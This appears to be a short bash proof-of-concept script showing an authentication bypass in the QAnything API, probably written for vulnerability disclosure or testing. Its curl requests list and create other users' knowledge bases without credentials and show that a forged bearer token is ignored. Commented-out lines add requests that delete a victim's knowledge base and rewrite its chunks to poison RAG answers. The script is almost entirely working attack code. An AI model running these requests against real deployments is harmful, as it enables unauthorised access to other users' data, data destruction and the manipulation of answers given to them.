#!/bin/bash
# QAnything (netease-youdao/QAnything) unauthenticated API PoC
# Tested 2026-12-11 against master HEAD (backend qanything-linux:v1.5.1, CPU mode)
# Usage: ./poc_curl.sh http://<host>:8777
BASE="${1:-http://127.0.0.1:8777}"
post() { curl -s -X POST "$BASE$1" -H 'Content-Type: application/json' -d "$2"; echo; }

echo "== 1) List knowledge bases of an arbitrary user (no credentials) =="
post /api/local_doc_qa/list_knowledge_base \
  '{"user_id":"admin","user_info":"1234","prompt":"","max_token":4096,"hybrid_search":false,"priority":0}'

echo "== 2) Create a knowledge base with no credentials =="
post /api/local_doc_qa/new_knowledge_base \
  '{"user_id":"aliceA","user_info":"1001","prompt":"","max_token":4096,"hybrid_search":false,"priority":0}'

echo "== 3) Same call with a forged Authorization header (header is ignored) =="
curl -s -X POST "$BASE/api/local_doc_qa/list_knowledge_base" \
  -H 'Content-Type: application/json' -H 'Authorization: Bearer forged-token-xyz' \
  -d '{"user_id":"aliceA","user_info":"1001","prompt":"","max_token":4096,"hybrid_search":false,"priority":0}'
echo

echo "== 4) Delete another user's knowledge base (replace KB id from step 2) =="
# post /api/local_doc_qa/delete_knowledge_base '{"user_id":"victim","user_info":"1234","kb_ids":["KBxxxxxxxx"]}'

echo "== 5) Rewrite chunks of another user's knowledge base (RAG answer poisoning) =="
# post /api/local_doc_qa/update_chunks '{"user_id":"victim","user_info":"1234","kb_id":"KB...","file_id":"...","chunk_ids":[...],"new_content":"attacker-controlled"}'

echo "== 6) Non-existent user returns HTTP 200 with an empty list (not 401/403) =="
post /api/local_doc_qa/list_knowledge_base \
  '{"user_id":"nosuchuser","user_info":"1234","prompt":"","max_token":4096,"hybrid_search":false,"priority":0}'
